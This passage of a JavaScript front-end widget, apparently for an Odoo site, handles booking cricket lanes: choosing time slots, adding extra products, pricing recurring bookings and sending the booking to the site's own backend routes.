import { rpc } from "@web/core/network/rpc";
import publicWidget from "@web/legacy/js/public/public_widget";
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

(function () {
    // Force reload when coming from browser history
    window.addEventListener("pageshow", function (event) {
        if (event.persisted || performance.getEntriesByType("navigation")[0]?.type === "back_forward") {
            window.location.replace("/book-lanes");
        }
    });

    // Handle back button explicitly
    window.addEventListener("popstate", function () {
        window.location.replace("/book-lanes");
    });
})();


publicWidget.registry.SlotSelection = publicWidget.Widget.extend({
    selector: ".availslot",

    events: {
        "change #datePicker": "_onDateChange",
        "click #todayBtn": "_onTodayClick",
        "click .slot": "_onSlotSelect",
        "click #confirmBtn": "_onSelectConfirm",
        "click .remove-slot": "_onRemoveSlot",
        "click .select-card": "_onReserveLaneClick",
        "click #confirmBtn": "_onSelectConfirm",
        "click .product-card button": "_onAddExtraProduct",
        "click .remove-extra-product": "_onRemoveExtraProduct",
        "change #toDate": "_onfromDateChange",
        "change #daySelector": "_onfromslotChange",
        "click #cancel_btn": "_onCancelBtn",

    },
    start: function () {
        return this._super(...arguments).then(() => {
            let today = new Date().toISOString().split("T")[0];
            if ($("#datePicker").length) {
                $("#datePicker").val(today);
            } else {
                console.warn("Date picker element not found.");
            }
            let reservedProductId = sessionStorage.getItem("reservedProductId");
            let reservedProductName = sessionStorage.getItem("reservedProductName");
            let clickTargetSelector = sessionStorage.getItem("clickTargetSelector");
            if (reservedProductName) {
                document.getElementById("selectedLane").innerText = reservedProductName;
            }

            sessionStorage.removeItem("selectedSlots");

            if (clickTargetSelector) {
                sessionStorage.removeItem("reservedProductId");
                sessionStorage.removeItem("reservedProductName");
                sessionStorage.removeItem("clickTargetSelector");

                setTimeout(() => {
                    let targetButton = $(`${clickTargetSelector}`);
                    if (targetButton.length) {
                        this._onReserveLaneClick({ currentTarget: targetButton[0] });
                        targetButton.trigger("click");
                    } else {
                        console.warn("No matching button found for Product ID:", reservedProductId);
                    }
                }, 10);
            }
        });
    },
    selectedSlots: [],
    selectedDate: "",
    slotPrices: {},
    selectedExtraProducts: [],
    selectedProductPrice: 0,

    _onAddExtraProduct: function (ev) {

        ev.preventDefault();
        let isRecurring = $("#recurringBooking").is(":checked");
        let addButton = $(ev.currentTarget);
        let cardElement = addButton.closest(".product-card");
        let productName = cardElement.find(".product-name").text();
        let productPrice = parseFloat(cardElement.find(".product-price").text().replace("$", "").trim());
        let productId = cardElement.data("product-id");
        let selectedSlotsContainer = $("#selectedSlot");
        let slotDetails = [];
        let slotDetail = [];

        Object.keys(this.selectedSlotsByLane).forEach(variantId => {
            let laneName = this.variantMap[variantId] || `Lane ${variantId}`;
            this.selectedSlotsByLane[variantId].forEach(slot => {
                let slotParts = slot.slotKey.split("-");
                let year = slotParts[1];
                let month = slotParts[2];
                let day = slotParts[3];
                let time = slotParts.slice(4).join("-");
                let formattedDate = `${year}-${month}-${day}`;
                let price = this.slotPrices[slot.slotKey] || slot.price || 0;
                slotDetails.push(`${time} on ${formattedDate} - ${laneName}`);
                slotDetail.push({
                    lane_name: laneName,
                    time: time,
                    date: formattedDate,
                    price: price
                });

            });
        });
        if (!isRecurring) {

            rpc('/check/extra-addons', {
                'product_id': productId,
                'slots': slotDetail
            }).then((response) => {
                if (response.available_extra_addons && response.available_extra_addons.length > 0) {
                    let modalBody = document.getElementById('modal-body');
                    modalBody.innerHTML = '';

                    let modalContent = `
            <p style="font-size: 18px; font-weight: bold;">
                ${productName} is already booked for the following time slots:
            </p>
            <ul style="font-size: 16px;">`;

                    response.available_extra_addons.forEach(addon => {
                        let message = `
                <li>
                    <strong style="font-size: 17px;">${addon.time}</strong> on
                    <strong style="font-size: 17px;">${addon.date}</strong>
                </li>`;
                        modalContent += message;
                    });

                    modalContent += '</ul>';
                    modalBody.innerHTML = modalContent;

                    $('#extraAddonsModal').modal('show');
                    return;
                }
                else if (response.available_extra_addons_exceed && response.available_extra_addons_exceed.length > 0) {
                    let modalBody = document.getElementById('modal-body');
                    modalBody.innerHTML = '';

                    let modalContent = `
            <p style="font-size: 18px; font-weight: bold;">
                ${productName} Exceed from Booking:
            </p>
            <ul style="font-size: 16px;">`;

                    response.available_extra_addons_exceed.forEach(addon => {
                        let message = `
                <li>
                    <strong style="font-size: 17px;">${addon}</strong>
                </li>`;
                        modalContent += message;
                    });

                    modalContent += '</ul>';
                    modalBody.innerHTML = modalContent;

                    $('#extraAddonsModal').modal('show');
                }
                else {
                    let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
                    let selectedSlotsCount = allSelectedSlots.length;
                    let totalProductPrice = productPrice;

                    if (this.selectedExtraProducts.some(p => p.productId === productId)) {
                        return;
                    }

                    this.selectedExtraProducts.push({
                        productId: productId,
                        name: productName,
                        price: totalProductPrice,
                    });

                    addButton.prop("disabled", true);

                    this._updateSelectedExtraProducts();
                    this._updateTotalPrice();
                }
            });
        }
        else {
            let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
            let selectedSlotsCount = allSelectedSlots.length;
            let totalProductPrice = productPrice;

            if (this.selectedExtraProducts.some(p => p.productId === productId)) {
                return;
            }

            this.selectedExtraProducts.push({
                productId: productId,
                name: productName,
                price: totalProductPrice,
            });

            addButton.prop("disabled", true);

            this._updateSelectedExtraProducts();

        }


    },

    _onfromslotChange: function (ev) {
        let selectedProductsContainer = $("#selectedProduct");
        let noOfDays = 0;
        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
        let selectedSlotsCount = allSelectedSlots.length / 2;

        let toDate = $("#toDate").val();
        if (isRecurring && fromDate && toDate) {
            let fromDateObj = new Date(fromDate);
            let toDateObj = new Date(toDate);
            let dayname = $("#daySelector").val();


            if (toDateObj >= fromDateObj) {
                while (fromDateObj <= toDateObj) {
                    if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                        noOfDays++;
                    }
                    fromDateObj.setDate(fromDateObj.getDate() + 1);
                }
            }
        }

        let productList = `<div class="list-group">`;
        this.selectedExtraProducts.forEach((product, index) => {
            productList += `
            <div class="list-group-item d-flex align-items-center justify-content-between">
                <span class="flex-grow-1">${product.name}</span>
                <span class="fw-bold mx-3">$${product.price.toFixed(2) * selectedSlotsCount * noOfDays}</span>
                <button class="btn btn-danger btn-sm remove-extra-product" data-product-id="${product.productId}" data-index="${index}">
                   <i class="fa fa-trash" aria-hidden="true"></i>
                </button>
            </div>`;
        });
        productList += `</div>`;
        selectedProductsContainer.html(productList);
        $("#selected_addons_count").text(this.selectedExtraProducts.length);
        let dropdown = $("#selectedproductDropdown");
        if (!dropdown.hasClass("show")) {
            dropdown.collapse("show");
        }
        this._updateSelectedSlots();
    },

    _onfromDateChange: function (ev) {
        let selectedProductsContainer = $("#selectedProduct");
        let noOfDays = 0;
        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let toDate = $("#toDate").val();
        if (isRecurring && fromDate && toDate) {
            let fromDateObj = new Date(fromDate);
            let toDateObj = new Date(toDate);
            let dayname = $("#daySelector").val();
            let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
            let selectedSlotsCount = allSelectedSlots.length / 2;


            if (toDateObj >= fromDateObj) {
                while (fromDateObj <= toDateObj) {
                    if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                        noOfDays++;
                    }
                    fromDateObj.setDate(fromDateObj.getDate() + 1);
                }
            }
        }

        let productList = `<div class="list-group">`;
        this.selectedExtraProducts.forEach((product, index) => {
            productList += `
            <div class="list-group-item d-flex align-items-center justify-content-between">
                <span class="flex-grow-1">${product.name}</span>
                <span class="fw-bold mx-3">$${product.price.toFixed(2) * selectedSlotsCount * noOfDays}</span>
                <button class="btn btn-danger btn-sm remove-extra-product" data-product-id="${product.productId}" data-index="${index}">
                   <i class="fa fa-trash" aria-hidden="true"></i>
                </button>
            </div>`;
        });
        productList += `</div>`;
        selectedProductsContainer.html(productList);
        $("#selected_addons_count").text(this.selectedExtraProducts.length);
        let dropdown = $("#selectedproductDropdown");
        if (!dropdown.hasClass("show")) {
            dropdown.collapse("show");
        }
        this._updateSelectedSlots();
    },
    _onRemoveExtraProduct: function (ev) {
        let productId = $(ev.currentTarget).data("product-id");
        this.selectedExtraProducts = this.selectedExtraProducts.filter(p => p.productId !== productId);
        this._updateSelectedExtraProducts();
        this._updateTotalPrice();
    },

    _updateSelectedExtraProducts: function () {
        let selectedProductsContainer = $("#selectedProduct");
        selectedProductsContainer.empty();
        let allSelectedSlots = Object.values(this.selectedSlotsByLane).flat();
        let selectedSlotsCount = allSelectedSlots.length / 2;
        if (this.selectedExtraProducts.length === 0) {
            selectedProductsContainer.html("<p class='text-center'>No extra product selected</p>");
            return;
        }
        let noOfDays = 0;
        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let toDate = $("#toDate").val();
        if (isRecurring && fromDate && toDate) {
            let fromDateObj = new Date(fromDate);
            let toDateObj = new Date(toDate);

            let dayname = $("#daySelector").val();


            if (toDateObj >= fromDateObj) {
                while (fromDateObj <= toDateObj) {
                    if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                        noOfDays++;
                    }
                    fromDateObj.setDate(fromDateObj.getDate() + 1);
                }
            }
        }


        let productList = `<div class="list-group">`;
        this.selectedExtraProducts.forEach((product, index) => {
            if (isRecurring) {
                productList += `
            <div class="list-group-item d-flex align-items-center justify-content-between">
                <span class="flex-grow-1">${product.name}</span>
                <span class="fw-bold mx-3">$${product.price.toFixed(2) * selectedSlotsCount * noOfDays}</span>
                <button class="btn btn-danger btn-sm remove-extra-product" data-product-id="${product.productId}" data-index="${index}">
                   <i class="fa fa-trash" aria-hidden="true"></i>
                </button>
            </div>`;
            }
            else {
                productList += `
            <div class="list-group-item d-flex align-items-center justify-content-between">
                <span class="flex-grow-1">${product.name}</span>
                <span class="fw-bold mx-3">$${product.price.toFixed(2) * selectedSlotsCount}</span>
                <button class="btn btn-danger btn-sm remove-extra-product" data-product-id="${product.productId}" data-index="${index}">
                   <i class="fa fa-trash" aria-hidden="true"></i>
                </button>
            </div>`;
            }

        });
        productList += `</div>`;

        selectedProductsContainer.html(productList);
        $("#selected_addons_count").text(this.selectedExtraProducts.length);
        let dropdown = $("#selectedproductDropdown");
        if (!dropdown.hasClass("show")) {
            dropdown.collapse("show");
        }
        $(".remove-extra-product").off("click").on("click", this._removeExtraProduct.bind(this));
    },
    _removeExtraProduct: function (ev) {
        let button = $(ev.currentTarget);
        let productId = button.data("product-id");
        let productIndex = button.data("index");
        this.selectedExtraProducts.splice(productIndex, 1);
        $(`.product-card[data-product-id='${productId}'] .btn-cls`).prop("disabled", false);

        this._updateSelectedExtraProducts();
        this._updateTotalPrice();

        let currentAddonsCount = parseInt($("#selected_addons_count").text()) || 0;
        let updatedAddonsCount = Math.max(0, currentAddonsCount - 1);
        $("#selected_addons_count").text(updatedAddonsCount);

        let selectedSlotsCount = parseInt($("#selected_slot_count").text()) || 0;
        $(".hide_cls").html(`
        <span id="selected_slot_count">${selectedSlotsCount}</span> SLOT(S) and
        <span id="selected_addons_count">${updatedAddonsCount}</span> Add-Ons SELECTED
    `);
    },

    _onReserveLaneClick: function (ev) {
        let addButton = $(".btn-cls");
        let lines = sessionStorage.getItem("selectedSlots");
        if (lines) {
            addButton.each((index, button) => {
                let $button = $(button);
                let productId = $button.closest(".product-card").data("product-id");

                let isProductSelected = this.selectedExtraProducts.some(p => p.productId === productId);

                $button.prop("disabled", isProductSelected);
            });
        }
        let cardElement = $(ev.currentTarget).closest(".card-container");
        let productId = cardElement.find("input[name='product_id']").val();
        let slotSelection = $("#slotSelection");
        $("#selectedProductconfirm").val(productId);
        $("#selectedProductId").val(productId);
        $(".card-container").removeClass("selected");
        cardElement.addClass("selected");
        let button = $(ev.currentTarget);
        let buttonSelector = `[data-id='${productId}']`;
        let productName = $("#selectedLane").text().trim();
        let selectedSlotstore = sessionStorage.getItem("selectedSlots");

        if (this.selectedProductId && this.selectedProductId !== productId && selectedSlotstore) {
            $('#confirmModal').modal('show');
            var self = this;
            $('#confirmModalAction').off('click').on('click', function () {
                $('#confirmModal').modal('hide');

                sessionStorage.removeItem("selectedSlots");
                sessionStorage.clear();
                sessionStorage.setItem("reservedProductId", productId);
                sessionStorage.setItem("clickTargetSelector", buttonSelector);
                sessionStorage.setItem("reservedProductName", productName);

                location.reload();
            });

            return;
        }

        this.selectedProductId = productId;

        return rpc('/my/add_to_cart', {
            'product_id': productId
        }).then((bookedSlots) => {
            slotSelection.show();
            this._generateSlots(new Date().toISOString().split("T")[0], bookedSlots);
            slotSelection[0].scrollIntoView({ behavior: "smooth", block: "start" });
        });
    },

    _onCancelBtn: function (ev) {
        let productName = sessionStorage.getItem("productName");
        if (productName) {
            $("#selectedLane").text(productName);
        } else {
            $("#selectedLane").text("None");
        }
        $(".card").removeClass("selected-card");
        let slotSelection = $("#slotSelection");
        slotSelection.show();
        slotSelection[0].scrollIntoView({ behavior: "smooth", block: "start" });
    },

    _onSelectConfirm: function (ev) {
        let productId = $("#selectedProductconfirm").val();
        $('#cnfrprdid').val(productId);
        let formattedDate = $("#datePicker").val();

        if (!this.selectedSlotsByLane || Object.keys(this.selectedSlotsByLane).length === 0) {
            console.error("No slots selected.");
            alert("Please select at least one slot before proceeding.");
            return;
        }

        let slotDetails = [];
        let slotDetail = [];
        let totalPrice = 0;

        Object.keys(this.selectedSlotsByLane).forEach(variantId => {
            let laneName = this.variantMap[variantId] || `Lane ${variantId}`;

            this.selectedSlotsByLane[variantId].forEach(slot => {
                let slotParts = slot.slotKey.split("-");
                let year = slotParts[1];
                let month = slotParts[2];
                let day = slotParts[3];
                let time = slotParts.slice(4).join("-");

                let formattedDate = `${year}-${month}-${day}`;
                let price = this.slotPrices[slot.slotKey] || slot.price || 0;

                slotDetails.push(`${time} on ${formattedDate} - ${laneName}`);

                slotDetail.push({
                    lane_name: laneName,
                    time: time,
                    date: formattedDate,
                    price: price
                });

                totalPrice += price;
            });
        });

        let selectedAddonsDict = {};
        this.selectedExtraProducts.forEach(product => {
            selectedAddonsDict[product.productId] = product.price;
        });

        totalPrice += this.selectedProductPrice || 0;

        let $confirmBtn = $("#confirmBtn");
        $confirmBtn.prop("disabled", true).text("Loading...");

        sessionStorage.removeItem("selectedSlots");
        sessionStorage.clear();

        let isRecurring = $("#recurringBooking").is(":checked");
        let fromDate = $("#fromDate").val();
        let toDate = $("#toDate").val();
        let dayname = $("#daySelector").val();
        let noOfDays = 0;

        let fromDateObj = new Date(fromDate);
        let toDateObj = new Date(toDate);

        if (toDateObj >= fromDateObj) {
            while (fromDateObj <= toDateObj) {
                if (fromDateObj.toLocaleDateString('en-US', { weekday: 'long' }) === dayname) {
                    noOfDays++;
                }
                fromDateObj.setDate(fromDateObj.getDate() + 1);
            }
        }

        rpc('/create_slot', {
            'product_id': productId,
            'selectedDate': formattedDate,
            'slots': slotDetail,
            'price': totalPrice,
            'selectedAddonsDict': selectedAddonsDict,
            'isRecurring': isRecurring,
            'fromDate': fromDate,
            'toDate': toDate,
            'dayname': dayname,
            'noOfDays': noOfDays,
        }).then((response) => {
            // Handle error status
            if (response.status === "error") {
                let modalBody = document.getElementById('modal-body-recurring');
                modalBody.innerHTML = '';

                let modalContent = `
                <p style="font-size: 18px; font-weight: bold;">
                    ${response.message}
                </p>
                <ul style="font-size: 16px;"></ul>`;

                modalBody.innerHTML = modalContent;
                $('#recurringModalPopup').modal('show');

                $confirmBtn.prop("disabled", false).text("PROCEED");
                return;
            }

            // Handle success - redirect properly
            if (response.status === "success" && response.redirect) {
                // Use window.location.href for proper navigation (not inside iframe)
                // This prevents CORS issues
                window.top.location.href = response.redirect;
            } else if (response.redirect) {
                // Fallback for old response format
                window.location.href = response.redirect;
            }
        }).catch((error) => {
            console.error("Error in slot booking:", error);
            alert("Something went wrong! Please try again.");
            $confirmBtn.prop("disabled", false).text("PROCEED");
        });
    },

    _onDateChange: function (ev) {
        let productId = $("#selectedProductId").val();
        this.selectedDate = $("#datePicker").val();
        return rpc('/date_change_cart', {
            'product_id': productId,
            'selectedDate': this.selectedDate,
        }).then((bookedSlots) => {
            this.selectedSlots = [];
            this._generateSlots(ev.target.value, bookedSlots);
            this._updateSelectedSlots();
        })
    },

    _onTodayClick: function () {
        let today = new Date().toISOString().split("T")[0];
        $("#datePicker").val(today);
        this.selectedDate = today;
        this.selectedSlots = [];
        this._generateSlots(today);
        this._updateSelectedSlots();
    },

    _onSlotSelect: function (ev) {
        let $slot = $(ev.currentTarget);
        let variantId = $slot.data("variant-id");
        let time = $slot.data("time");
        let date = $slot.data("date");
        let productId = $("#selectedProductId").val();
        let productName = $("#selectedLane").text().trim();
        sessionStorage.setItem("productName", productName);

        let slotKey = `${variantId}-${date}-${time}`;
        let price = this.slotPrices[slotKey] || $slot.data("price") || 500;

        if (!productId) {
            console.error("Product ID is missing from slot element!");
            return;
        }

        if (!this.selectedSlotsByLane) {
            this.selectedSlotsByLane = {};
        }
        if (!this.selectedSlotsByLane[variantId]) {
            this.selectedSlotsByLane[variantId] = [];
        }

        let selectedLaneSlots = this.selectedSlotsByLane[variantId];
        let selectedSlotIndex = selectedLaneSlots.findIndex(s => s.slotKey === slotKey);
        let requiredSlots = productName === "Box Cricket" ? 2 : 2;
        if (selectedSlotIndex !== -1) {
            if (selectedLaneSlots.length === requiredSlots) {
                this.selectedSlotsByLane[variantId] = [];
                $(".slot[data-variant-id='" + variantId + "']").removeClass("selected text-white").css("background-color", "white");
                $(".slot[data-variant-id='" + variantId + "']").removeClass("selected-slot");
                this.updateCart(productId, -requiredSlots, -selectedLaneSlots.reduce((sum, s) => sum + s.price, 0));
            }

            else {
                let deselectedSlot = selectedLaneSlots.splice(selectedSlotIndex, 1)[0];
                let $deselectedSlotElem = $(".slot[data-variant-id='" + variantId + "'][data-time='" + time + "']");
                let $nextSlot = $deselectedSlotElem.next(`.slot[data-variant-id='${variantId}']`);

                $deselectedSlotElem.removeClass("selected text-white").css("background-color", "#f1f1f1");
                $deselectedSlotElem.removeClass("selected-slot");

                if ($nextSlot.length && $nextSlot.hasClass("selected")) {
                    let nextTime = $nextSlot.data("time");
                    let nextSlotKey = `${variantId}-${date}-${nextTime}`;
                    let nextSlotIndex = selectedLaneSlots.findIndex(s => s.slotKey === nextSlotKey);

                    if (nextSlotIndex !== -1) {
                        selectedLaneSlots.splice(nextSlotIndex, 1);
                    }
                    $nextSlot.removeClass("selected text-white").css("background-color", "#f1f1f1");
                    $nextSlot.removeClass("selected-slot");
                }

                this.updateCart(productId, -1, -price);
            }
            this._toggleAddButton();
            this._updateSelectedExtraProducts();
            this._updateSelectedSlots();
            return;
        }

        let slotsToSelect = [$slot];
        let nextSlot = $slot;
        let totalPrice = price;
        const convertTo24Hour = (timeStr) => {
            const [time, modifier] = timeStr.split(' ');
            let [hours, minutes] = time.split(':');
            hours = parseInt(hours);
            minutes = parseInt(minutes);

            if (modifier === 'PM' && hours !== 12) hours += 12;
            if (modifier === 'AM' && hours === 12) hours = 0;

            return hours * 60 + minutes;
        };

        if (selectedLaneSlots.length === 0) {
            for (let i = 1; i < requiredSlots; i++) {
                nextSlot = nextSlot.next(`.slot[data-variant-id='${variantId}']`);

                if (nextSlot.length > 0 && !nextSlot.hasClass("booked-slot") && !nextSlot.hasClass("selected")) {
                    let nextTime = nextSlot.data("time");
                    let nextSlotKey = `${variantId}-${date}-${nextTime}`;
                    let nextPrice = this.slotPrices[nextSlotKey] || nextSlot.data("price") || 500;

                    slotsToSelect.push(nextSlot);
                    totalPrice += nextPrice;
                } else {
                    $('#slotWarningModal').modal('show');

                    setTimeout(() => {
                        $('#slotWarningModal').modal('hide');

                        $slot.removeClass("selected text-white").css("background-color", "#f1f1f1");
                        $slot.removeClass("selected-slot");
                    }, 2000);
                    return;
                }
            }
        }
        else {
            const lastSelectedSlot = selectedLaneSlots[selectedLaneSlots.length - 1];
            const lastSelectedTime = convertTo24Hour(lastSelectedSlot.slotKey.split('-').pop());
            const currentTime = convertTo24Hour($slot.data('time'));

            if (currentTime - lastSelectedTime === 30) {
                console.log('Continuous slot detected. Selecting 1 slot.');
            }
            if ((lastSelectedTime > currentTime) && (lastSelectedTime - currentTime === 30 || lastSelectedTime - currentTime === 60)) {
                console.log('Continuous slot detected. Selecting 1 slot.(in Reverse Pattern ...)');
            }
            else {
                console.log('Non-continuous slot detected. Selecting 2 slots.');
                for (let i = 1; i < requiredSlots; i++) {
                    nextSlot = nextSlot.next(`.slot[data-variant-id='${variantId}']`);

                    if (nextSlot.length > 0 && !nextSlot.hasClass('booked-slot') && !nextSlot.hasClass('selected')) {
                        let nextTime = nextSlot.data('time');
                        let nextSlotKey = `${variantId}-${date}-${nextTime}`;
                        let nextPrice = this.slotPrices[nextSlotKey] || nextSlot.data('price') || 500;

                        slotsToSelect.push(nextSlot);
                        totalPrice += nextPrice;
                    } else {
                        console.warn('Not enough continuous slots available!');
                        return;
                    }
                }
            }
        }

        slotsToSelect.forEach(slot => {
            let slotTime = slot.data("time");
            let slotKey = `${variantId}-${date}-${slotTime}`;
            let slotPrice = this.slotPrices[slotKey] || slot.data("price") || 500;

            selectedLaneSlots.push({ slotKey: slotKey, price: slotPrice });
            slot.addClass("selected text-white").css("background-color", "#28a745");
        });

        this.updateCart(productId, slotsToSelect.length, totalPrice);
        this._saveSlotsToSession();
        this._toggleAddButton();
        this._updateSelectedSlots();
        this._updateSelectedExtraProducts();
        $("#selectedSlotDropdown").addClass("show").css("display", "block");
        $("#selectedSlotDropdown").prev("button").attr("aria-expanded", "true");
    },

    _saveSlotsToSession: function () {
        sessionStorage.setItem("selectedSlots", JSON.stringify(this.selectedSlotsByLane));
    },

    _restoreSlotsFromSession: function () {
        let savedSlots = sessionStorage.getItem("selectedSlots");
        if (savedSlots) {
            this.selectedSlotsByLane = JSON.parse(savedSlots);
            Object.keys(this.selectedSlotsByLane).forEach(variantId => {
                this.selectedSlotsByLane[variantId].forEach(slot => {
                    let $slotElem = $(".slot[data-variant-id='" + variantId + "'][data-time='" + slot.slotKey.split("-")[2] + "']");
                    if ($slotElem.length) {
                        $slotElem.addClass("selected text-white").css("background-color", "#28a745");
                    }
                });
            });
        }
    },



    //_generateSlots: function (selectedDate, bookedSlots = {}) {
    //    let tbody = $("#slotTable");
    //    tbody.empty();
    //    let productId = $("#selectedProductId").val();
    //    console.log(productId, "selectedProductId");
    //
    //    return rpc('/get_slot_prices_and_variants', {
    //        'product_id': productId
    //    }).then((response) => {
    //        let prices = response.prices;
    //        let variants = response.variants;
    //        let restrictedLanes = response.box_data;
    //        let formattedLanes = {};
    //        let newRestrictedLanes = {};
    //        let publishedLanes = response.published_lanes;
    //        let slotData = response.slot_data;
    //
    //        let selectedDay = new Date(selectedDate).toLocaleString('en-us', { weekday: 'long' }).toLowerCase();
    //        let dayPrices = slotData[selectedDay] || {};
    //
    //        for (let box in restrictedLanes) {
    //            let lanes = restrictedLanes[box].lanes;
    //            let productName = lanes[0].split(" (Lane")[0].trim();
    //            let formattedLanesArray = lanes.map(lane => {
    //                let match = lane.match(/\(Lane \d+\)/);
    //                return match ? match[0].replace(/[()]/g, "").trim() : lane;
    //            });
    //            formattedLanes[box] = {
    //                product: productName,
    //                lanes: formattedLanesArray
    //            };
    //        }
    //
    //        let originalLanes = formattedLanes;
    //        for (let box in originalLanes) {
    //            let product = originalLanes[box].product.split(",")[0].trim();
    //            let lanes = originalLanes[box].lanes;
    //            newRestrictedLanes[box] = {
    //                product: product,
    //                lanes: lanes
    //            };
    //        }
    //        restrictedLanes = newRestrictedLanes;
    //
    //        if (!variants.length) {
    //            console.error("No variants found for the product.");
    //            return;
    //        }
    //
    //        let filteredVariants = variants.filter(variant => {
    //            let laneName = variant.name;
    //            let isPublished = publishedLanes.includes(laneName);
    //            let isBoxCricket = $("#selectedLane").text().trim() === "Box Cricket";
    //            return !(isBoxCricket && !isPublished);
    //        });
    //
    //        if (!filteredVariants.length) {
    //            console.error("No published variants available.");
    //            $("#dateHeader").html("");
    //            return;
    //        }
    //
    //        this.variantMap = {};
    //        filteredVariants.forEach(variant => {
    //            this.variantMap[variant.id] = variant.name;
    //        });
    //
    //        let dateHeader = filteredVariants.map(variant => `<th>${variant.name}</th>`).join("");
    //        $("#dateHeader").html(dateHeader);
    //
    //        let morningSlots = this._getTimeSlots(dayPrices.morning_start_time, dayPrices.morning_end_time);
    //        let eveningSlots = this._getTimeSlots(dayPrices.evening_start_time, dayPrices.evening_end_time);
    //
    //        let row = "<tr>";
    //        filteredVariants.forEach(variant => {
    //            let laneName = variant.name;
    //            let laneContent = `<td class="lane-column" data-variant-id="${variant.id}" data-lane-name="${laneName}" style="padding: 5px; vertical-align: top;">`;
    //
    //            // Render morning slots
    //            morningSlots.forEach(time => {
    //                let slotKey = `${variant.id}-${selectedDate}-${time}`;
    //                let productName = $("#selectedLane").text().trim();
    //                let isBooked = this._isSlotBooked(selectedDate, time, bookedSlots, laneName, productName, restrictedLanes);
    //                let price = dayPrices.morning_price;
    //
    //                this.slotPrices[slotKey] = price;
    //
    //                let slotClass = "available-slot";
    //                if (isBooked) {
    //                    slotClass = "booked-slot";
    //                } else if (this._isPastTime(time, selectedDate)) {
    //                    slotClass = "past-slot";
    //                }
    //
    //                let slotContent = `<small class="slot-text">${isBooked ? `<del>${time}</del>` : time}<br></small>`;
    //
    //                laneContent += `<div class="slot ${slotClass}"
    //                                    data-variant-id="${variant.id}"
    //                                    data-time="${time}"
    //                                    data-date="${selectedDate}"
    //                                    data-price="${price}">
    //                                    ${slotContent}
    //                                </div>`;
    //            });
    //
    //            // Divider between morning and evening
    //            laneContent += `<div class="slot-divider" style="border-top: 1px dashed #ccc; margin: 10px 0;"></div>`;
    //
    //            // Render evening slots
    //            eveningSlots.forEach(time => {
    //                let slotKey = `${variant.id}-${selectedDate}-${time}`;
    //                let productName = $("#selectedLane").text().trim();
    //                let isBooked = this._isSlotBooked(selectedDate, time, bookedSlots, laneName, productName, restrictedLanes);
    //                let price = dayPrices.evening_price;
    //
    //                this.slotPrices[slotKey] = price;
    //
    //                let slotClass = "available-slot";
    //                if (isBooked) {
    //                    slotClass = "booked-slot";
    //                } else if (this._isPastTime(time, selectedDate)) {
    //                    slotClass = "past-slot";
    //                }
    //
    //                let slotContent = `<small class="slot-text">${isBooked ? `<del>${time}</del>` : time}<br></small>`;
    //
    //                laneContent += `<div class="slot ${slotClass}"
    //                                    data-variant-id="${variant.id}"
    //                                    data-time="${time}"
    //                                    data-date="${selectedDate}"
    //                                    data-price="${price}">
    //                                    ${slotContent}
    //                                </div>`;
    //            });
    //
    //            laneContent += `</td>`;
    //            row += laneContent;
    //        });
    //        row += "</tr>";
    //        tbody.append(row);
    //
    //        this._restoreSlotsFromSession();
    //        this._updateSelectedSlots();
    //
    //        $(".available-slot").off("click").on("click", function () {
    //            if (!$(this).hasClass("past-slot")) {
    //                $(this).toggleClass("selected-slot");
    //            }
    //        });
    //    });
    //},

    // Add this function to force reload slots after payment
    _reloadSlots: function () {
        this.lastGeneratedDate = null; // Reset cache
        this.isGeneratingSlots = false;
        let selectedDate = $("#selectedDate").val();
        if (selectedDate) {
            this._generateSlots(selectedDate);
        }
    },

    // Update _generateSlots to clear cache properly
    _generateSlots: function (selectedDate, bookedSlots = {}) {
        if (this.isGeneratingSlots) {
            console.warn("Slot generation is already in progress.");
            return;
        }

        // ✅ REMOVE THIS CHECK to allow refresh
        // if (this.lastGeneratedDate === selectedDate) {
        //     console.log("Slots already generated for this date.");
        //     return;
        // }

        this.isGeneratingSlots = true;
        this.lastGeneratedDate = selectedDate;

        let tbody = $("#slotTable");
        tbody.empty();

        let productId = $("#selectedProductId").val();

        return rpc('/get_slot_prices_and_variants', {
            'product_id': productId,
            'selected_date': selectedDate,
            '_': new Date().getTime()  // ✅ Cache buster
        }).then((response) => {
            let variants = response.variants;
            let restrictedLanes = response.box_data;
            let formattedLanes = {};
            let newRestrictedLanes = {};
            let publishedLanes = response.published_lanes;
            let slotData = response.slot_data;
            let bookedSlotsFromBackend = response.booked_slots || [];
            let peakSlots = response.peak_slots || [];
            let peakPrice = response.peak_price || 0;
            this.peakSlots = peakSlots;
            this.peakPrice = peakPrice;

            // ✅ Debug: Log booked slots
            console.log("Booked slots from backend:", bookedSlotsFromBackend);

            // ✅ Convert booked slots array to lookup object
            let bookedSlotsMap = {};
            bookedSlotsFromBackend.forEach(slot => {
                let key = `${slot.lane_name}-${slot.date}-${slot.time}`;
                bookedSlotsMap[key] = {
                    isBooked: true,
                    customerName: slot.customer_name || null
                };
                console.log("Marking as booked:", key);
            });

            let selectedDay = new Date(selectedDate).toLocaleString('en-us', { weekday: 'long' }).toLowerCase();
            let dayPrices = slotData[selectedDay] || {};

            for (let box in restrictedLanes) {
                let lanes = restrictedLanes[box].lanes;
                let productName = (lanes[0] || '').split(" (Lane")[0]?.trim() || 'Unknown';
                let formattedLanesArray = lanes.map(lane => {
                    let match = lane.match(/\(Lane \d+\)/);
                    return match ? match[0].replace(/[()]/g, "").trim() : lane;
                });
                formattedLanes[box] = {
                    product: productName,
                    lanes: formattedLanesArray
                };
            }

            let originalLanes = formattedLanes;
            for (let box in originalLanes) {
                let product = originalLanes[box].product.split(",")[0].trim();
                let lanes = originalLanes[box].lanes;
                newRestrictedLanes[box] = {
                    product: product,
                    lanes: lanes
                };
            }
            restrictedLanes = newRestrictedLanes;

            if (!variants.length) {
                console.error("No variants found for the product.");
                return;
            }

            let filteredVariants = variants.filter(variant => {
                let laneName = variant.name;
                let isPublished = publishedLanes.includes(laneName);
